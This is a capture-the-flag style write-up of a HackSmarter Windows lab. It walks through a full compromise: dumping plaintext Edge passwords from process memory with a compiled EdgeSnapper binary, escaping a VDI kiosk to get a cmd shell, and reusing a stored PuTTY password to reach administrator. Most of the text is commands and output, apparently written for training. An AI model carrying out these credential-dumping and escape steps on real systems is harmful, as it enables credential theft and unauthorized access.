---
created: 2026-12-07
tags:
  - note
  - journal
  - cyberStuff
title: HackSmarter - edge
date: 2026-12-07T08:53:24.184Z
lastmod: 2026-12-08T12:32:44.024Z
---
as Tyler said , this whole lab is based on a security flaw on the edge browser that was claimed as a feature by Microsoft.

link:https://www.hacksmarter.org/courses/9e79d5ba-34f9-4202-a58c-c7bb45491f47/take/edge

desc:

```
Vantara is a private company formed in 2024 by Billionaire Blairo Maggi's nephew, Ênio Rezende, under the Hut 8 / private equity umbrella. It operates as a hyperscale data center and AI infrastructure company.

Vantara is positioning itself as a vertically integrated AI infrastructure provider owning the physical layer (land, power, buildings) through to the compute layer competing in the same space as CoreWeave, DataBank, and similar operators.

You have been asked to conduct a Penetration Test against the organization.

The client wants you to do an "assumed breach" pentest, so they have provided you with starting credentials.


Username: jmorris
Password: Fabricat!on2024

```

start the vpn , lets start with the enumeration with rustscan, maybe we will use it later.

we have initial access with the creds provided :

```bash
┌──(k㉿kali)-[~]
└─ evil-winrm -u 'jmorris' -p 'Fabricat!on2024' -i 10.1.47.162

Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents>
```

the users on the machine(at least for now):

```powershell
*Evil-WinRM* PS C:\Users> dir -force


    Directory: C:\Users


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----          5/8/2026   5:31 PM                Administrator
d--hsl          4/1/2024   7:26 AM                All Users
d-rh--          5/1/2026   1:09 AM                Default
d--hsl          4/1/2024   7:26 AM                Default User
d-----          5/8/2026   5:34 PM                jmorris
d-----          5/9/2026  11:19 AM                jmorris.EC2AMAZ-RF8VAN5
d-r---        11/20/2024  11:32 PM                Public
d-----          5/8/2026   5:26 PM                svc_vdi
d-----          5/9/2026  12:34 PM                svc_vdi.VANTARAOPS
d-----         5/10/2026   1:22 PM                svc_vdi_mgmt
-a-hs-          4/1/2024   7:01 AM            174 desktop.ini


*Evil-WinRM* PS C:\Users>
```

exploring the machine files

```powershell
*Evil-WinRM* PS C:\VantaraOps> type README.txt
Vantara Industries ? Operations Share
======================================
\\VANTARAOPS\VantaraOps

Folders:
  Scripts\   ? IT-managed automation scripts
  Logs\      ? Workstation health logs (auto-generated)
  Reports\   ? Weekly production reports

Access issues: helpdesk@vantara-industries.com
*Evil-WinRM* PS C:\VantaraOps\IT> dir


    Directory: C:\VantaraOps\IT


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----          5/9/2026   4:53 PM           1470 asset_register.txt
-a----          5/9/2026   4:53 PM            675 helpdesk_log.txt
-a----          5/9/2026   4:53 PM            832 network_notes.txt
-a----          5/9/2026   4:53 PM            674 password_policy.txt


*Evil-WinRM* PS C:\VantaraOps\IT> type password_policy.txt
Vantara Industries — IT Password Policy (Summary)
Effective: 2024-01-01
Policy owner: Aaron Griffin (agriffin)

Standard user accounts:   Min 12 chars, complexity required, 90-day expiry
Service accounts:         Min 16 chars, complexity required, no expiry
Administrator accounts:   Min 16 chars, complexity required, no expiry
Kiosk accounts:           Managed by IT — do not share

Accounts flagged in last audit:
  svc_backup — password noted as weak by plant staff (INC0044001 open)
  asrep_svc  — pre-auth disabled, pending decommission (INC0039201 open)

Lockout: 5 bad attempts, 15-minute lockout
MFA: required for VPN and remote access — Duo Security
*Evil-WinRM* PS C:\VantaraOps\IT>

```

knowing that the exploitation on this machine is based on the edge browser (from the name) we can list the process to see if the edge browser is running:

```bash
*Evil-WinRM* PS C:\VantaraOps\IT> Get-Process

Handles  NPM(K)    PM(K)      WS(K)     CPU(s)     Id  SI ProcessName
-------  ------    -----      -----     ------     --  -- -----------
    122       7     1436       8416              3740   0 AggregatorHost
    182      12    19008      21172              2796   0 amazon-ssm-agent
    145      10     1704       3948              6528   0 conhost
    454      22     1968       7300               512   0 csrss
    250      15     1988       7268               584   1 csrss
    453      20     6944      28932       0.22   5684   1 ctfmon
    145       9     2176       9780              2136   0 dllhost
    773      45    37588      70452              1268   1 dwm
   2047      60    28248     132696       3.05   1916   1 explorer
     42       6     1396       5168               880   0 fontdrvhost
     42       7     1708       5988               884   1 fontdrvhost
      0       0       60          8                 0   0 Idle
   1204      25     5428      24700               732   0 lsass
    220      15     2820       4132              4364   0 MicrosoftEdgeUpdate
    114       9     2536       5676              7416   0 MpCmdRun
    380      15     8780      23040              2912   0 MpDefenderCoreService
    244      15     3124      13280              2172   0 msdtc
    283      22    26608      60832       0.34   2260   1 msedge
    227      13     9344      27900       0.14   3020   1 msedge
    187      10     2800      16284       0.05   3532   1 msedge
    397      23    15856      43948       1.00   3568   1 msedge
    183      10     9508      22668       0.11   3652   1 msedge
    330      19    13504      38208       0.39   3716   1 msedge
    221      18    21988      39248       0.11   4048   1 msedge
   1527      57    59960     167716       3.78   7112   1 msedge
    888     237   293032     270740              3032   0 MsMpEng
    206      38     4028      14008              6596   0 NisSrv
      0      18    16316      68524                96   0 Registry
    138       9     1712      14424       0.05   3152   1 RuntimeBroker
    339      17     4916      32244       0.36   5836   1 RuntimeBroker
    404      20     5228      36896       0.28   5884   1 RuntimeBroker
    777      36    25164      98168       1.34   5708   1 SearchHost
    422      17     6960      20528              5716   0 SecurityHealthService
    632      11     4748      11568               716   0 services
    373      19     6372      39296       0.13   3504   1 ShellHost
    510      17     6104      35896       1.03   4052   1 sihost
     58       4     1128       1620               380   0 smss
    453      22     5952      22288              2400   0 spoolsv
    841      38    39404     108372       1.36   5724   1 StartMenuExperienceHost
    639      21     5092      18668               348   0 svchost
    241      12     2512      12848               404   0 svchost
    174      10     1816       9692               408   0 svchost
    264      13     2752      15776       0.05    456   1 svchost
    920      22     7084      31924               852   0 svchost
   1002      18     5248      14904               968   0 svchost
    316      13     2960      14688              1016   0 svchost
    206      12     2316      12736              1032   0 svchost
    163       9     1676       9012              1040   0 svchost
    115       7     1264       7000              1096   0 svchost
    253      10     1900      10684              1104   0 svchost
    127      16     3276       9024              1120   0 svchost
    718      18     4356      18388              1200   0 svchost
    405      13    17740      24232              1336   0 svchost
    207      11     2460      14736              1360   0 svchost
    189      10     1864       9836              1368   0 svchost
    172      10     2060      10512              1380   0 svchost
    153       8     1372       7512              1400   0 svchost
    179       9     1600       8796              1432   0 svchost
    171      10     1784      10592              1476   0 svchost
    147       9     1552       9572              1504   0 svchost
    167      10     1844       9540              1512   0 svchost
    268      15     2740      10964              1616   0 svchost
    345      16     5376      15724              1676   0 svchost
    198      10     1872      11292              1712   0 svchost
    162       9     1532       9108              1800   0 svchost
    130       8     1340       8240              1812   0 svchost
    238      11     2340      10344              1820   0 svchost
    345      11     2044      11584              2124   0 svchost
    308      18     4652      30012              2132   0 svchost
    190      12     1964      15624              2200   0 svchost
    145       7     1544       7964              2340   0 svchost
    218      10     2292      12580              2348   0 svchost
    421      31     8644      22596              2468   0 svchost
    179      10     1824      10008              2512   0 svchost
    240      14     2196      12080              2572   0 svchost
    398      15     6980      20648              2720   0 svchost
    196      23     2788      13592              2728   0 svchost
    575      23    17572      50588              2736   0 svchost
    122       8     1488       9116              2756   0 svchost
    377      15     2744      14032              2776   0 svchost
    139       9     1576       8496              2872   0 svchost
    263      13     2988      16676              2880   0 svchost
    298       9     7424      18648              2888   0 svchost
    130       7     1268       7240              2932   0 svchost
    206      11     2212      11012              2956   0 svchost
    211      13     1844       9968              2980   0 svchost
    267      26     3056      16148              3000   0 svchost
    237      11     2828      20376              3012   0 svchost
    158      10     1764       9400              3916   0 svchost
    191      15     6388      13416              4000   0 svchost
    202      11     2900      12632              4024   0 svchost
    327      15     4224      21600       0.19   4148   1 svchost
    343      16     5452      31108       0.34   4164   1 svchost
    131       9     1660       9588              4172   0 svchost
    254      16     4040      17772              4180   0 svchost
    137       8     1724       8764              4184   0 svchost
    259      14     3396      16464              4408   0 svchost
    181      10     2784      18216       0.05   4496   1 svchost
    258      14     3460      24280              4548   0 svchost
    266      14     3240      18600              4780   0 svchost
    264      20     7816      17336              4912   0 svchost
    296      15     8148      14036              4920   0 svchost
    161      10     1892       9920              5064   0 svchost
    137       9     1716       8456              5104   0 svchost
    159      10     1632      11236              5436   0 svchost
    186      10     2408      13420              5928   0 svchost
    132       8     1476      10104       0.05   6008   1 svchost
    285      14     3716      19912              6168   0 svchost
    233      13     3000      20320              6636   0 svchost
    496      30    10064      27664              6740   0 svchost
    287      12     2620      15464              7408   0 svchost
   2169       0       44        156                 4   0 System
    356      21    14596      25624              1160   0 taskhostw
    223      22     4168      16216       0.11   4356   1 taskhostw
    290      16   224556     187908               308   0 TiWorker
    146      10     1888       9728              6776   0 TrustedInstaller
    198      12    11900      13352              3024   0 VantaraMonitor
    162      11     1516       9476               632   0 wininit
    294      14     2928      16508               648   1 winlogon
    178      11     2556      12352              8056   0 WmiPrvSE
   1015      29    64056      89388       1.42   3728   0 wsmprovhost

```

and its running good.\
what the security flaw is edge does:\
![](/images/blog-ul-meu/static/Pasted%20image%2020261207111215.png)

ok knowing that we can search online for a tool that dumps the password form edge memory.\
and we found edgesnaper :https://github.com/Dragkob/EdgeSnapper\
follow the commands bellow:

```bash

// some may need to install this first 
sudo apt install g++-mingw-w64-x86-64

// we will use the beta path , in the readme they are swapped 

┌──(k㉿kali)-[~/Downloads/edge/EdgeSnapper/PathBeta]
└─ x86_64-w64-mingw32-g++ edgeSnapper.cpp -o edgeSnapper.exe -static -static-libgcc -static-libstdc++ -ldbghelp -lpsapi


┌──(k㉿kali)-[~/Downloads/edge/EdgeSnapper/PathBeta]
└─ pwd
/home/k/Downloads/edge/EdgeSnapper/PathBeta

┌──(k㉿kali)-[~/Downloads/edge/EdgeSnapper/PathBeta]
└─ ls
edgeSnapper.cpp  edgeSnapper.exe

┌──(k㉿kali)-[~/Downloads/edge/EdgeSnapper/PathBeta]
└─
```

after we compile and got a .exe , go into the already running instance of `evil-winrm` and upload the .exe  , run : `upload <YOUR_FULL_PATH_TO_THE_.EXE>` on the instance\
after that we can run it , and we got some new creds:

```powershell
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Desktop> ./edgeSnapper.exe
[*] Scanning processes for msedge.exe
[+] Found msedge.exe at PID 7112

[*] Creating handle to process 7112
[+] Handle to process acquired!

[*] Attempting Process Snapshot...
[+] Process successfully Snapshotted!

[*] Scanning frozen snapshot regions...
------------------------------------------
Username/eMail: jmorris
Password:       JFH823*&%^&21jdsf823&$*sjksa812723
------------------------------------------
Username/eMail: svc_vdi
Password:       V@ntara#Ops1
------------------------------------------
Username/eMail: jmorris
Password:       Fabricat!on2025
------------------------------------------
Username/eMail: sburns
Password:       875&%(#@hjdJFU823kFKh8234
------------------------------------------
Username/eMail: jmorris
Password:       1qazxsw2!QAZXSW@

[*] Task complete.
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Desktop>
```

cool.\
now we will use remmina to rdp to some of this new accounts , because they don't have configured the evil-winrm on them\
use the svc\_vdi one\
![](/images/blog-ul-meu/static/Pasted%20image%2020261207115006.png)\
on this page use the same creds again\
![](/images/blog-ul-meu/static/Pasted%20image%2020261207115031.png)\
exploring the dashboard we found this link\
![](/images/blog-ul-meu/static/Pasted%20image%2020261207115214.png)

> click a few times on it , it will reset the login procces beacuse dvi are buggy , after 3 or 4 times it should open a webpage that looks like this\
> ![](/images/blog-ul-meu/static/Pasted%20image%2020261207115138.png)

inside the url bar insert this\
`C:\windows\system32\cmd.exe`\
a cmd.exe will start to download.\
![](/images/blog-ul-meu/static/Pasted%20image%2020261207115352.png)\
after its finished run it\
![](/images/blog-ul-meu/static/Pasted%20image%2020261207115436.png)\
and we have a new shell to work with\
![](/images/blog-ul-meu/static/Pasted%20image%2020261207115444.png)\
after we explore it a lil bit we see a putty.conf , which is a .ssh file configuration\
![](/images/blog-ul-meu/static/Pasted%20image%2020261207115612.png)\
the content

```powershell
C:\Users\svc_vdi.VANTARAOPS\Documents>type putty.conf                                                                   $session = "VDI-MGMT"                                                                                                                                                                                                                           New-Item -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Force | Out-Null                                                                                                                                                           Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name HostName     -Value "10.10.10.25"     Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Protocol     -Value "ssh"             Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name PortNumber   -Value 22                Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name UserName     -Value "svc_vdi_mgmt"    Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name TerminalType -Value "xterm"           Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Compression  -Value 1                 Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name TryAgent     -Value 1                 Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name PingInterval -Value 30                Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Password     -Value "56tyghbn%^TYGHBN"                                                                                                                        Write-Host "PuTTY session '$session' created."                                                              
```

and we can see another sets of cred to authenticate with\
run :

```
evil-winrm -u 'svc_vdi_mgmt' -p '56tyghbn%^TYGHBN' -i <YOUR_IP>
```

this account has administrative proprieties , so we can go to the Administrator user .

```powershell

*Evil-WinRM* PS C:\Users\svc_vdi_mgmt\Desktop> cd C:\Users\Administrator\Destop
Cannot find path 'C:\Users\Administrator\Destop' because it does not exist.
At line:1 char:1
+ cd C:\Users\Administrator\Destop
+ ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : ObjectNotFound: (C:\Users\Administrator\Destop:String) [Set-Location], ItemNotFoundException
    + FullyQualifiedErrorId : PathNotFound,Microsoft.PowerShell.Commands.SetLocationCommand
*Evil-WinRM* PS C:\Users\svc_vdi_mgmt\Desktop> cd C:\Users\Administrator\Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir
\

    Directory: C:\Users\Administrator\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        11/14/2024   1:03 AM            470 EC2 Feedback.url
-a----        11/14/2024   1:03 AM            501 EC2 Microsoft Windows Guide.url
-a----          5/8/2026   5:15 PM           2355 Microsoft Edge.lnk
-a----         5/11/2026  11:30 AM             60 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
1ts_N0t_a_BuG_1ts_a_F3atur3
*Evil-WinRM* PS C:\Users\Administrator\Desktop>
```

and we found the flag , gg.
